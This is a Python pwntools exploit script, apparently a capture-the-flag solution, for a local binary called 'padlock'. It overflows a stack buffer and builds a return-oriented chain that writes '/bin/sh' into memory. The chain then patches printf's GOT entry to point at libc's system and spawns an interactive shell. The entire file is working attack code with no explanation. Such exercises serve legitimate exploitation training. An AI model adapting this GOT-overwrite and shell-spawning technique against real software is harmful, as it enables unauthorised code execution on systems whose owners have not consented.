#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./padlock', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis", "--"]

p = process(elf.path)

gdb.attach(p)

OFFSET_TO_RIP = 80+8
DELTA = libc.sym["system"] - libc.sym["printf"] & 0xffffffffffffffff  # complemento a 2
pop_rdi_ret = elf.sym["pop_rdi_ret"]
pop_rsi_ret = elf.sym["pop_rsi_ret"]
pop_rdx_ret = elf.sym["pop_rdx_ret"]
ret_gadget = elf.sym["ret_gadget"]
add_what_where = elf.sym["add_what_where"]

p.recvuntil(b"combination: ")

BIN_SH = u64(b"/bin/sh\x00")

payload = flat(
    b"A"*OFFSET_TO_RIP,
    p64(ret_gadget),
    p64(pop_rsi_ret), p64(BIN_SH),
    p64(pop_rdi_ret), p64(elf.sym.vault),
    p64(add_what_where),

    p64(pop_rsi_ret), p64(DELTA),
    p64(pop_rdi_ret), p64(elf.got["printf"]),
    p64(add_what_where),

    p64(pop_rdi_ret), p64(elf.sym.vault),
    p64(pop_rsi_ret), p64(0),
    p64(pop_rdx_ret), p64(0),
    p64(elf.plt["printf"])
)
p.send(payload)

p.interactive()
